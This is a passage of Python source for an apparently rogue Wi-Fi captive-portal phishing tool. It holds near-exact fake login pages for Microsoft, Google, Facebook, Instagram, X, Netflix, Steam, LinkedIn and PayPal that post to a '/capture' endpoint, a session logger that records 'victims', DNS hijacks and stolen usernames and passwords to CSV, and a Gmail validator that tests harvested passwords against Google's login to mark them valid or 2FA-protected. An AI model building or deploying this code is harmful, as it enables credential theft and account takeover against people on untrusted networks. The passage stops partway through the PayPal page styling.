        lowered = html.lower()

        if status in (429, 403):
            return "RATE", "google throttled", status
        if "wrong password" in lowered or "incorrect password" in lowered:
            return "INVALID", "password wrong", status
        if "couldn't find your google account" in lowered:
            return "INVALID", "account not found", status
        if ("2-step verification" in lowered or "2-step" in lowered
                or "two-step" in lowered or "totp" in lowered
                or "verify it’s you" in lowered):
            return "2FA", "password correct + 2FA", status
        if "welcome" in lowered or "myaccount.google.com" in lowered \
                or "accountchooser" in lowered:
            return "VALID", "logged in", status
        if status == 200 and account_ok and "password" in lowered:
            return "INVALID", "password rejected", status
        return "UNKNOWN", f"http {status}", status

    def _print(self, rec: dict) -> None:
        v = rec["verdict"]
        color = {
            "VALID": C.GRN,
            "2FA": C.YEL,
            "EMAIL_OK": C.CYN,
            "INVALID": C.RED,
            "RATE": C.MAG,
            "UNKNOWN": C.D,
        }.get(v, C.D)
        badge = {
            "VALID": "✔ VALID",
            "2FA": "🔐 2FA",
            "EMAIL_OK": "ℹ EXISTS",
            "INVALID": "✘ WRONG",
            "RATE": "⏳ RATE",
            "UNKNOWN": "? UNKN",
        }.get(v, v)
        print()
        print(f"  {C.B}{color}┌─── GMAIL VALIDATION ────────────────────────┐{C.R}")
        print(f"  {color}│{C.R}  {C.B}{rec['email']}{C.R}")
        print(f"  {color}│{C.R}  pass  {C.YEL}{rec['password']}{C.R}")
        print(f"  {color}│{C.R}  {color}{C.B}{badge}{C.R}  "
              f"{C.D}{rec['detail']}{C.R}")
        print(f"  {C.B}{color}└──────────────────────────────────────────────┘{C.R}\n")

# ═════════════════════════════════════════════════════════════════════
# SESSION
# ═════════════════════════════════════════════════════════════════════

class Session:
    MAX_SEEN_HOSTNAMES = 500

    def __init__(self, base_dir: Path, keep_last: int = 20) -> None:
        base_dir.mkdir(parents=True, exist_ok=True)
        self.dir = base_dir / f"session_{int(time.time())}"
        self.dir.mkdir(parents=True, exist_ok=True)
        self.event_log = self.dir / "events.jsonl"
        self.credentials: list[dict] = []
        self.victims: dict[str, dict] = {}
        self._lock = threading.Lock()
        self._cred_hashes: set[str] = set()
        self._event_fp = self.event_log.open("a", buffering=1)
        self._prune_old(base_dir, keep_last)

        self.seen_hostnames: set[str] = set()
        self._hostnames_lock = threading.Lock()

        self.gmail_validator: Optional[GmailValidator] = None

        global _LOG_FILE_HANDLE, _DNS_LOG_HANDLE, _TRAFFIC_LOG_HANDLE, _VALIDATED_HANDLE
        try:
            _LOG_FILE_HANDLE = (self.dir / "pysniff.log").open("a", buffering=1)
            _DNS_LOG_HANDLE = (self.dir / "dns_hijacks.txt").open("a", buffering=1)
            _TRAFFIC_LOG_HANDLE = (self.dir / "traffic.txt").open("a", buffering=1)
            _VALIDATED_HANDLE = (self.dir / "validated.txt").open("a", buffering=1)
        except Exception:
            pass

    @staticmethod
    def _prune_old(base_dir: Path, keep_last: int) -> None:
        sessions = sorted(base_dir.glob("session_*"),
                          key=lambda p: p.stat().st_mtime, reverse=True)
        for old in sessions[keep_last:]:
            try:
                import shutil
                shutil.rmtree(old, ignore_errors=True)
            except Exception:
                pass

    def event(self, event_type: str, **fields) -> None:
        with self._lock:
            rec = {"ts": ts(), "event": event_type, **fields}
            try:
                self._event_fp.write(json.dumps(rec, default=str) + "\n")
            except Exception:
                pass

    def add_credential(self, ip: str, username: str, password: str,
                       os_name: str, scheme: str,
                       kind: str = "login") -> bool:
        username = str(username)[:512]
        password = str(password)[:512]
        h = hashlib.sha256(f"{ip}:{username}:{password}".encode()).hexdigest()[:16]
        with self._lock:
            if h in self._cred_hashes:
                return False
            self._cred_hashes.add(h)
            entry = {
                "time": ts(), "ip": ip, "username": username,
                "password": password, "os": os_name, "scheme": scheme,
                "kind": kind, "hash": h,
            }
            self.credentials.append(entry)
        self.event("credential", **entry)
        return True

    def record_victim_hit(self, ip: str, os_name: str, kind: str,
                           probe: str = "") -> None:
        with self._lock:
            v = self.victims.setdefault(ip, {
                "ip": ip, "first_seen": ts(), "os": os_name,
                "hits": 0, "redirects": 0, "dns_hits": 0,
                "probes": Counter(),
            })
            v["hits"] += 1
            v["last_seen"] = ts()
            if kind == "redirect":
                v["redirects"] += 1
            if probe:
                v["probes"][probe] += 1

    def record_dns(self, ip: str, domain: str, qtype: str) -> None:
        with self._lock:
            v = self.victims.get(ip)
            if v:
                v["dns_hits"] = v.get("dns_hits", 0) + 1
        self.event("dns_hijack", ip=ip, domain=domain, qtype=qtype)
        _mirror(_DNS_LOG_HANDLE, f"[{ts()}] {ip:<16} {qtype:<5} {domain}")
        if qtype == "A" and domain:
            with self._hostnames_lock:
                if len(self.seen_hostnames) < self.MAX_SEEN_HOSTNAMES:
                    self.seen_hostnames.add(domain)

    def record_traffic(self, line: str) -> None:
        _mirror(_TRAFFIC_LOG_HANDLE, f"[{ts()}] {line}")

    def close(self) -> None:
        global _LOG_FILE_HANDLE, _DNS_LOG_HANDLE, _TRAFFIC_LOG_HANDLE, _VALIDATED_HANDLE
        try:
            self._event_fp.close()
        except Exception:
            pass
        if self.gmail_validator:
            try:
                self.gmail_validator.close()
            except Exception:
                pass
        for name in ("_LOG_FILE_HANDLE", "_DNS_LOG_HANDLE",
                     "_TRAFFIC_LOG_HANDLE", "_VALIDATED_HANDLE"):
            h = globals().get(name)
            if h:
                try: h.close()
                except Exception: pass
                globals()[name] = None

    def export(self) -> dict:
        started = None
        if self.victims:
            started = min(v["first_seen"] for v in self.victims.values())
        # Convert Counter → dict for JSON
        victims_out = []
        for v in self.victims.values():
            vv = dict(v)
            if isinstance(vv.get("probes"), Counter):
                vv["probes"] = dict(vv["probes"])
            victims_out.append(vv)
        summary = {
            "portal": None, "started": started,
            "credentials": self.credentials,
            "victims": victims_out,
            "gmail_validations": (
                self.gmail_validator.results if self.gmail_validator else []
            ),
        }
        try:
            (self.dir / "summary.json").write_text(
                json.dumps(summary, indent=2, default=str))
        except Exception as e:
            log(f"JSON export failed: {e}", "warn")

        if self.credentials:
            try:
                csv_path = self.dir / "credentials.csv"
                with csv_path.open("w", newline="") as f:
                    w = csv.DictWriter(f, fieldnames=[
                        "time", "ip", "os", "scheme", "kind",
                        "username", "password", "hash"])
                    w.writeheader()
                    for c in self.credentials:
                        w.writerow(c)
            except Exception as e:
                log(f"CSV export failed: {e}", "warn")

        if self.gmail_validator and self.gmail_validator.results:
            try:
                csv_path = self.dir / "gmail_validations.csv"
                with csv_path.open("w", newline="") as f:
                    w = csv.DictWriter(f, fieldnames=[
                        "time", "email", "password",
                        "verdict", "detail", "http"])
                    w.writeheader()
                    for r in self.gmail_validator.results:
                        w.writerow(r)
            except Exception as e:
                log(f"Gmail CSV export failed: {e}", "warn")
        return summary

# ═════════════════════════════════════════════════════════════════════
# PORTAL SHELL + FORM HELPERS
# ═════════════════════════════════════════════════════════════════════

def _shell(title: str, body_class: str, inner: str, extra_css: str = "") -> str:
    return f"""<!DOCTYPE html>
<html lang="en" data-theme="light">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="color-scheme" content="light dark">
<meta name="referrer" content="no-referrer">
<title>{title}</title>
<link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 16 16'><text y='14' font-size='14'>🔒</text></svg>">
<style>
:root {{
  --font-sans: -apple-system, BlinkMacSystemFont, "Segoe UI Variable", "Segoe UI", Roboto, "Helvetica Neue", Arial, "Noto Sans", sans-serif;
  --font-mono: ui-monospace, SFMono-Regular, "SF Mono", Menlo, Consolas, monospace;
  --radius: 8px;
  --transition: 180ms cubic-bezier(.4,0,.2,1);
}}
*, *::before, *::after {{ box-sizing: border-box; }}
html, body {{ margin: 0; padding: 0; }}
body {{
  font-family: var(--font-sans);
  -webkit-font-smoothing: antialiased;
  min-height: 100vh;
  min-height: 100dvh;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  padding: max(16px, env(safe-area-inset-top)) 16px max(16px, env(safe-area-inset-bottom));
  font-size: 15px;
  line-height: 1.5;
}}
a {{ color: inherit; }}
button, input {{ font-family: inherit; font-size: inherit; }}
input, button {{ -webkit-appearance: none; appearance: none; }}
.hp {{ position: absolute !important; left: -9999px !important; width: 1px; height: 1px; overflow: hidden; }}
.card {{
  width: 100%; max-width: 440px; border-radius: var(--radius);
  padding: 44px 44px 36px; position: relative;
}}
@media (max-width: 480px) {{
  .card {{ padding: 32px 24px 24px; border-radius: 0; max-width: 100%; }}
  body {{ padding: 0; }}
}}
.card h1 {{ font-size: 24px; font-weight: 600; margin: 0 0 8px; letter-spacing: -0.01em; }}
.card .sub {{ font-size: 15px; margin: 0 0 28px; line-height: 1.45; }}
.card .sub strong {{ font-weight: 600; }}
.field {{ position: relative; margin-bottom: 12px; }}
.field input {{
  width: 100%; padding: 12px 14px; border-radius: 6px; font-size: 15px; outline: none;
  transition: border-color var(--transition), box-shadow var(--transition), background var(--transition);
}}
.field input::placeholder {{ opacity: .55; }}
.card .actions {{ margin-top: 24px; }}
.card button[type=submit] {{
  width: 100%; padding: 11px 16px; border: none; border-radius: 6px;
  font-size: 15px; font-weight: 600; cursor: pointer;
}}
.card .meta {{
  margin-top: 26px; font-size: 12px; display: flex;
  justify-content: space-between; align-items: center;
  gap: 12px; flex-wrap: wrap;
}}
.card .meta a {{ text-decoration: none; }}
.card .meta a:hover {{ text-decoration: underline; }}
.card .foot {{ margin-top: 20px; font-size: 11px; line-height: 1.5; text-align: center; }}
@media (prefers-reduced-motion: reduce) {{
  *, *::before, *::after {{ animation-duration: .01ms !important; transition-duration: .01ms !important; }}
}}
{extra_css}
</style>
</head>
<body class="{body_class}">
{inner}
</body>
</html>"""


def _form(action: str = "/capture", user_label: str = "Username",
          user_ph: str = "Username", pass_label: str = "Password",
          pass_ph: str = "Password", button: str = "Sign in",
          user_ac: str = "username", autofocus: bool = True) -> str:
    af = " autofocus" if autofocus else ""
    return f"""
<form method="POST" action="{action}" autocomplete="on" novalidate>
  <input class="hp" type="text" name="email" tabindex="-1" autocomplete="off" aria-hidden="true">
  <div class="field">
    <input id="u" name="username" type="text"
           placeholder="{user_ph}" autocomplete="{user_ac}"
           aria-label="{user_label}" required spellcheck="false"
           autocapitalize="none" autocorrect="off"{af}>
  </div>
  <div class="field">
    <input id="p" name="password" type="password"
           placeholder="{pass_ph}" autocomplete="current-password"
           aria-label="{pass_label}" required>
  </div>
  <div class="actions"><button type="submit">{button}</button></div>
</form>"""


# ─── Portals ─────────────────────────────────────────────────────────

# ── Microsoft ────────────────────────────────────────────────────────
MS_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 23 23" width="108" height="24" aria-hidden="true">
<path fill="#f25022" d="M1 1h10v10H1z"/><path fill="#7fba00" d="M12 1h10v10H12z"/>
<path fill="#00a4ef" d="M1 12h10v10H1z"/><path fill="#ffb900" d="M12 12h10v10H12z"/></svg>"""
MS_PORTAL = _shell("Sign in to your account", "ms",
    f"""
<main class="card" role="main">
  <div class="brand">{MS_LOGO}</div>
  <h1>Sign in</h1>
  <div class="sub">to continue to <strong>Microsoft 365</strong></div>
  {_form(button="Sign in", user_ph="Email, phone, or Skype", pass_ph="Password")}
  <div class="meta">
    <a href="#" onclick="return false">Forgot password?</a>
    <a href="#" onclick="return false">Sign in with a security key</a>
  </div>
  <div class="foot">Your account is protected by Microsoft security.</div>
</main>""",
    """
body.ms { background: #f2f2f2; color: #1b1b1b; font-family: "Segoe UI", -apple-system, BlinkMacSystemFont, Roboto, "Helvetica Neue", sans-serif; }
body.ms .card { background: #fff; box-shadow: 0 2px 6px rgba(0,0,0,.08); border-radius: 2px; padding: 44px 44px 36px; }
body.ms .card .brand { margin-bottom: 20px; }
body.ms .card h1 { font-size: 24px; font-weight: 600; color: #1b1b1b; }
body.ms .card .sub { font-size: 15px; color: #1b1b1b; }
body.ms .field input { border: 1px solid #8a8886; background: #fff; color: #1b1b1b; border-bottom-width: 2px; border-radius: 4px; padding: 6px 10px 6px 10px; font-size: 15px; height: 36px; }
body.ms .field input:focus { border-color: #0067b8; box-shadow: 0 0 0 1px #0067b8; }
body.ms .card button[type=submit] { background: #0067b8; color: #fff; border-radius: 2px; padding: 8px 16px; font-size: 15px; font-weight: 600; height: 32px; }
body.ms .card button[type=submit]:hover { background: #005da6; }
body.ms .card .meta a { color: #0067b8; font-size: 13px; }
body.ms .card .foot { color: #605e5c; font-size: 12px; }
""")

# ── Google ───────────────────────────────────────────────────────────
GOOGLE_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" width="40" height="40" aria-hidden="true">
<path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
<path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
<path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
<path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/></svg>"""
GOOGLE_PORTAL = _shell("Sign in – Google Accounts", "gg",
    f"""
<main class="card" role="main">
  <div class="brand">{GOOGLE_LOGO}</div>
  <h1>Sign in</h1>
  <div class="sub">Use your Google Account</div>
  {_form(button="Next", user_ph="Email or phone", pass_ph="Enter your password")}
  <div class="meta">
    <a href="#" onclick="return false">Forgot email?</a>
    <a href="#" onclick="return false">Create account</a>
  </div>
  <div class="foot">Use your Google Account to sign in to this network.</div>
</main>""",
    """
body.gg { background: #fff; color: #202124; font-family: Roboto, -apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif; }
body.gg .card { background: #fff; border: 1px solid #dadce0; border-radius: 8px; padding: 48px 40px 36px; max-width: 448px; }
body.gg .card .brand { text-align: center; margin-bottom: 16px; }
body.gg .card h1 { text-align: center; font-size: 24px; font-weight: 400; color: #202124; margin-bottom: 8px; }
body.gg .card .sub { text-align: center; font-size: 16px; color: #202124; margin-bottom: 28px; }
body.gg .field input { border: 1px solid #dadce0; background: #fff; color: #202124; border-radius: 4px; padding: 13px 15px; font-size: 16px; height: 56px; }
body.gg .field input:focus { border-color: #1a73e8; box-shadow: 0 0 0 1px #1a73e8; }
body.gg .card button[type=submit] { background: #1a73e8; color: #fff; border-radius: 4px; font-weight: 500; font-size: 14px; padding: 10px 24px; height: 36px; width: auto; }
body.gg .card button[type=submit]:hover { background: #1765cc; }
body.gg .card .meta { justify-content: space-between; margin-top: 32px; }
body.gg .card .meta a { color: #1a73e8; font-size: 14px; font-weight: 500; }
body.gg .card .foot { color: #5f6368; text-align: left; font-size: 12px; margin-top: 32px; }
""")

# ── Facebook ─────────────────────────────────────────────────────────
FB_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 36 36" width="48" height="48" aria-hidden="true">
<circle cx="18" cy="18" r="18" fill="#1877F2"/>
<path fill="#fff" d="M25 18a7 7 0 1 0-8.09 6.92v-4.9h-1.75V18h1.75v-1.52c0-1.73 1.03-2.69 2.61-2.69.76 0 1.55.14 1.55.14v1.7h-.87c-.86 0-1.13.53-1.13 1.08V18h1.92l-.31 2.02h-1.61v4.9A7 7 0 0 0 25 18z"/></svg>"""
FACEBOOK_PORTAL = _shell("Log into Facebook", "fb",
    f"""
<main class="card" role="main">
  <div class="brand">{FB_LOGO}</div>
  <h1>Log into Facebook</h1>
  <div class="sub">to continue to <strong>Wi‑Fi Network</strong></div>
  {_form(button="Log In", user_ph="Email address or phone number",
         pass_ph="Password", user_ac="email")}
  <div class="meta">
    <a href="#" onclick="return false">Forgotten password?</a>
    <a href="#" onclick="return false">Create new account</a>
  </div>
</main>""",
    """
body.fb { background: #f0f2f5; color: #1c1e21; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.fb .card { background: #fff; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1); padding: 44px 44px 36px; }
body.fb .card .brand { text-align: center; margin-bottom: 12px; }
body.fb .card h1 { text-align: center; font-size: 20px; font-weight: 600; }
body.fb .card .sub { text-align: center; color: #606770; font-size: 15px; }
body.fb .field input { border: 1px solid #dddfe2; background: #fff; color: #1c1e21; border-radius: 6px; padding: 14px 16px; font-size: 17px; }
body.fb .field input:focus { border-color: #1877f2; box-shadow: 0 0 0 2px #e7f3ff; }
body.fb .card button[type=submit] { background: #1877f2; color: #fff; border-radius: 6px; font-size: 20px; font-weight: 700; padding: 10px 16px; }
body.fb .card button[type=submit]:hover { background: #166fe5; }
body.fb .card .meta { justify-content: center; margin-top: 20px; }
body.fb .card .meta a { color: #1877f2; font-size: 14px; }
""")

# ── Instagram ────────────────────────────────────────────────────────
IG_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" width="52" height="52" aria-hidden="true">
<defs><radialGradient id="ig" cx="30%" cy="107%" r="150%">
<stop offset="0%" stop-color="#fdf497"/><stop offset="5%" stop-color="#fdf497"/>
<stop offset="45%" stop-color="#fd5949"/><stop offset="60%" stop-color="#d6249f"/>
<stop offset="90%" stop-color="#285AEB"/></radialGradient></defs>
<rect width="48" height="48" rx="12" fill="url(#ig)"/>
<rect x="11" y="11" width="26" height="26" rx="7" fill="none" stroke="#fff" stroke-width="2.5"/>
<circle cx="24" cy="24" r="6" fill="none" stroke="#fff" stroke-width="2.5"/>
<circle cx="33" cy="15" r="1.6" fill="#fff"/></svg>"""
INSTAGRAM_PORTAL = _shell("Login • Instagram", "ig",
    f"""
<main class="card" role="main">
  <div class="brand">{IG_LOGO}</div>
  <h1>Log in to Instagram</h1>
  <div class="sub">Sign in to continue to <strong>Wi‑Fi Network</strong></div>
  {_form(button="Log in", user_ph="Phone number, username, or email",
         pass_ph="Password", user_ac="username")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Forgot password?</a>
  </div>
</main>""",
    """
body.ig { background: #fafafa; color: #262626; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.ig .card { background: #fff; border: 1px solid #dbdbdb; border-radius: 1px; padding: 40px 40px 30px; }
body.ig .card .brand { text-align: center; margin-bottom: 20px; }
body.ig .card h1 { text-align: center; font-size: 20px; font-weight: 600; color: #8e8e8e; margin-bottom: 12px; }
body.ig .card .sub { text-align: center; color: #8e8e8e; font-size: 14px; margin-bottom: 24px; }
body.ig .field input { border: 1px solid #dbdbdb; background: #fafafa; color: #262626; border-radius: 3px; font-size: 14px; padding: 9px 8px 7px; }
body.ig .field input:focus { border-color: #a8a8a8; background: #fff; }
body.ig .card button[type=submit] { background: #0095f6; color: #fff; border-radius: 8px; font-weight: 600; font-size: 14px; padding: 7px 16px; margin-top: 8px; }
body.ig .card button[type=submit]:hover { background: #1877f2; }
body.ig .card .meta a { color: #00376b; font-size: 12px; }
""")

# ── X ────────────────────────────────────────────────────────────────
X_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="40" height="40" fill="currentColor" aria-hidden="true">
<path d="M18.244 2.25h3.308l-7.227 8.26 8.502 11.24H16.17l-5.214-6.817L4.99 21.75H1.68l7.73-8.835L1.254 2.25H8.08l4.713 6.231zm-1.161 17.52h1.833L7.084 4.126H5.117z"/></svg>"""
X_PORTAL = _shell("Log in to X. It's what's happening", "x",
    f"""
<main class="card" role="main">
  <div class="brand">{X_LOGO}</div>
  <h1>Sign in to X</h1>
  <div class="sub">to continue to <strong>Wi‑Fi Network</strong></div>
  {_form(button="Next", user_ph="Phone, email, or username",
         pass_ph="Password", user_ac="username")}
  <div class="meta">
    <a href="#" onclick="return false">Forgot password?</a>
    <a href="#" onclick="return false">Sign up</a>
  </div>
</main>""",
    """
body.x { background: #000; color: #e7e9ea; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.x .card { background: #000; max-width: 380px; padding: 40px 32px 36px; }
body.x .card .brand { text-align: center; margin-bottom: 20px; color: #e7e9ea; }
body.x .card h1 { text-align: center; font-size: 26px; font-weight: 700; }
body.x .card .sub { text-align: center; color: #71767b; font-size: 15px; }
body.x .field input { border: 1px solid #333639; background: #000; color: #e7e9ea; border-radius: 4px; padding: 12px 14px; font-size: 15px; }
body.x .field input:focus { border-color: #1d9bf0; box-shadow: 0 0 0 1px #1d9bf0; }
body.x .card button[type=submit] { background: #e7e9ea; color: #0f1419; border-radius: 999px; font-weight: 700; font-size: 15px; padding: 10px 16px; }
body.x .card button[type=submit]:hover { background: #d7dbdc; }
body.x .card .meta { justify-content: center; margin-top: 28px; }
body.x .card .meta a { color: #1d9bf0; font-size: 13px; }
""")

# ── Netflix ──────────────────────────────────────────────────────────
NETFLIX_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 111 30" width="140" height="38" aria-hidden="true">
<g fill="#E50914"><path d="M105.062 14.28L111 30c-1.75-.25-3.499-.563-5.28-.845l-3.345-8.686-3.437 7.969c-1.687-.282-3.344-.376-5.031-.595l6.031-13.75L94.468 0h5.063l3.062 7.874L105.875 0h5.124zM90.47 0h-4.594v27.25c1.5.094 3.062.156 4.594.343zm-8.563 26.937c-4.187-.281-8.375-.53-12.656-.625V0h4.687v21.875c2.688.062 5.375.28 7.969.405zm-19.062-1.25c-1.437 0-2.875.031-4.25.062V0h4.25zM54.687 4.219c-1.562.218-3.125.437-4.687.687V0h4.687zm-5.656-4.157c-1.781.281-3.594.562-5.312.937V30c1.75-.344 3.5-.594 5.25-.844V.062zm-8.406 26.53c-1.375-.156-2.781-.312-4.156-.437V0h4.156zm-9.125-3.157c-4.062.625-8.156 1.469-12.219 2.156L0 0h4.875l6.531 23.344L14.938 0h4.719z"/></g></svg>"""
NETFLIX_PORTAL = _shell("Netflix - Sign In", "nf",
    f"""
<main class="card" role="main">
  <div class="brand">{NETFLIX_LOGO}</div>
  <h1>Sign In</h1>
  <div class="sub">to continue to <strong>Netflix</strong></div>
  {_form(button="Sign In", user_ph="Email or phone number",
         pass_ph="Password", user_ac="email")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Forgot password?</a>
  </div>
  <div class="foot">New to Netflix? <a href="#" onclick="return false" style="color:#fff;text-decoration:underline">Sign up now</a>.</div>
</main>""",
    """
body.nf { background: #000; color: #fff; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.nf .card { background: rgba(0,0,0,.75); border-radius: 4px; padding: 60px 68px 40px; max-width: 450px; }
body.nf .card .brand { margin-bottom: 28px; }
body.nf .card h1 { font-size: 32px; font-weight: 700; color: #fff; }
body.nf .card .sub { color: #b3b3b3; font-size: 16px; }
body.nf .field input { background: #333; border: none; color: #fff; border-radius: 4px; padding: 16px 20px; font-size: 16px; }
body.nf .field input:focus { background: #454545; }
body.nf .card button[type=submit] { background: #e50914; color: #fff; border-radius: 4px; font-size: 16px; font-weight: 500; padding: 16px; margin-top: 24px; }
body.nf .card button[type=submit]:hover { background: #f40612; }
body.nf .card .meta a { color: #b3b3b3; font-size: 13px; }
body.nf .card .foot { color: #737373; text-align: left; margin-top: 40px; font-size: 16px; }
""")

# ── Steam ────────────────────────────────────────────────────────────
STEAM_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="48" height="48" fill="currentColor" aria-hidden="true">
<path d="M11.979 0C5.678 0 .511 4.86.022 11.037l6.432 2.658c.545-.371 1.203-.59 1.912-.59.063 0 .125.004.188.006l2.861-4.142V8.91c0-2.495 2.028-4.524 4.524-4.524 2.494 0 4.524 2.031 4.524 4.527s-2.03 4.525-4.524 4.525h-.105l-4.076 2.911c0 .052.004.105.004.159 0 1.875-1.515 3.396-3.39 3.396-1.635 0-3.016-1.173-3.331-2.727L.436 15.27C1.862 20.307 6.486 24 11.979 24c6.627 0 11.999-5.373 11.999-12S18.605 0 11.979 0z"/></svg>"""
STEAM_PORTAL = _shell("Sign in to Steam", "st",
    f"""
<main class="card" role="main">
  <div class="brand">{STEAM_LOGO}</div>
  <h1>Sign in</h1>
  <div class="sub">with your <strong>Steam account</strong></div>
  {_form(button="Sign in", user_ph="Steam account name",
         pass_ph="Password", user_ac="username")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">I can't sign in</a>
  </div>
</main>""",
    """
body.st { background: radial-gradient(1200px 600px at 50% 0%, #1b2838 0%, #0b1219 70%); color: #c7d5e0; font-family: "Motiva Sans", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.st .card { background: rgba(23,32,43,.92); border-radius: 3px; box-shadow: 0 0 20px rgba(0,0,0,.6); padding: 44px 44px 36px; }
body.st .card .brand { text-align: center; margin-bottom: 8px; color: #66c0f4; }
body.st .card h1 { font-size: 22px; font-weight: 400; color: #c7d5e0; }
body.st .card .sub { color: #8996a3; font-size: 14px; }
body.st .card .sub strong { color: #66c0f4; }
body.st .field input { background: #1b2838; border: 1px solid #56707f; color: #c7d5e0; border-radius: 3px; padding: 10px 12px; font-size: 14px; }
body.st .field input:focus { border-color: #66c0f4; }
body.st .card button[type=submit] { background: linear-gradient(135deg, #67c1f5, #417a9b); color: #fff; border-radius: 3px; padding: 13px; font-size: 15px; font-weight: 500; }
body.st .card button[type=submit]:hover { background: linear-gradient(135deg, #4fa8e0, #2c5d7e); }
body.st .card .meta a { color: #66c0f4; font-size: 13px; }
""")

# ── LinkedIn ─────────────────────────────────────────────────────────
LI_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="40" height="40" fill="#0a66c2" aria-hidden="true">
<path d="M20.447 20.452h-3.554v-5.569c0-1.328-.027-3.037-1.852-3.037-1.853 0-2.136 1.445-2.136 2.939v5.667H9.351V9h3.414v1.561h.046c.477-.9 1.637-1.85 3.37-1.85 3.601 0 4.267 2.37 4.267 5.455v6.286zM5.337 7.433a2.062 2.062 0 01-2.063-2.065 2.063 2.063 0 112.063 2.065zm1.782 13.019H3.555V9h3.564v11.452zM22.225 0H1.771C.792 0 0 .774 0 1.729v20.542C0 23.227.792 24 1.771 24h20.451C23.2 24 24 23.227 24 22.271V1.729C24 .774 23.2 0 22.222 0h.003z"/></svg>"""
LINKEDIN_PORTAL = _shell("Sign In to LinkedIn", "li",
    f"""
<main class="card" role="main">
  <div class="brand">{LI_LOGO}</div>
  <h1>Sign in</h1>
  <div class="sub">to continue to <strong>LinkedIn</strong></div>
  {_form(button="Sign in", user_ph="Email or phone",
         pass_ph="Password", user_ac="email")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Forgot password?</a>
  </div>
  <div class="foot">New to LinkedIn? <a href="#" onclick="return false" style="color:#0a66c2">Join now</a></div>
</main>""",
    """
body.li { background: #f3f2ef; color: #000000e6; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.li .card { background: #fff; border-radius: 8px; box-shadow: 0 4px 12px rgba(0,0,0,.15); padding: 44px 44px 36px; max-width: 400px; }
body.li .card .brand { margin-bottom: 12px; }
body.li .card h1 { font-size: 32px; font-weight: 600; }
body.li .card .sub { color: #00000099; font-size: 15px; }
body.li .field input { border: 1px solid rgba(0,0,0,.5); background: #fff; color: #000000e6; border-radius: 4px; padding: 14px; font-size: 16px; }
body.li .field input:focus { border-color: #0a66c2; box-shadow: 0 0 0 1px #0a66c2; }
body.li .card button[type=submit] { background: #0a66c2; color: #fff; border-radius: 28px; font-weight: 600; padding: 14px; font-size: 16px; }
body.li .card button[type=submit]:hover { background: #004182; }
body.li .card .meta a { color: #0a66c2; font-size: 14px; }
body.li .card .foot { color: #00000099; margin-top: 24px; font-size: 14px; }
""")

# ── PayPal ───────────────────────────────────────────────────────────
PP_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 28" width="36" height="42" aria-hidden="true">
<path fill="#003087" d="M8.1 27.3H2.4c-.3 0-.6-.3-.5-.6L6.4 1.1C6.5.7 6.8.5 7.2.5h9.5c5.3 0 8.4 2.7 7.7 8.1-.6 4.9-4.3 7.6-9.3 7.6H11c-.4 0-.7.3-.8.7L8.9 26.7c-.1.3-.4.6-.8.6z"/></svg>"""
PAYPAL_PORTAL = _shell("Log in to your PayPal account", "pp",
    f"""
<main class="card" role="main">
  <div class="brand">{PP_LOGO}</div>
  <h1>Log in</h1>
  <div class="sub">to continue to <strong>PayPal</strong></div>
  {_form(button="Log In", user_ph="Email or mobile number",
         pass_ph="Password", user_ac="email")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Forgot your password?</a>
  </div>
</main>""",
    """
body.pp { background: #fff; color: #2c2e2f; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.pp .card { background: #fff; max-width: 400px; padding: 44px 44px 36px; }
body.pp .card .brand { text-align: center; margin-bottom: 12px; }
body.pp .card h1 { text-align: center; font-size: 24px; font-weight: 400; }
body.pp .card .sub { text-align: center; color: #6c7378; font-size: 15px; }
body.pp .field input { border: 1px solid #9da3a6; background: #fff; color: #2c2e2f; border-radius: 4px; padding: 14px; font-size: 16px; }
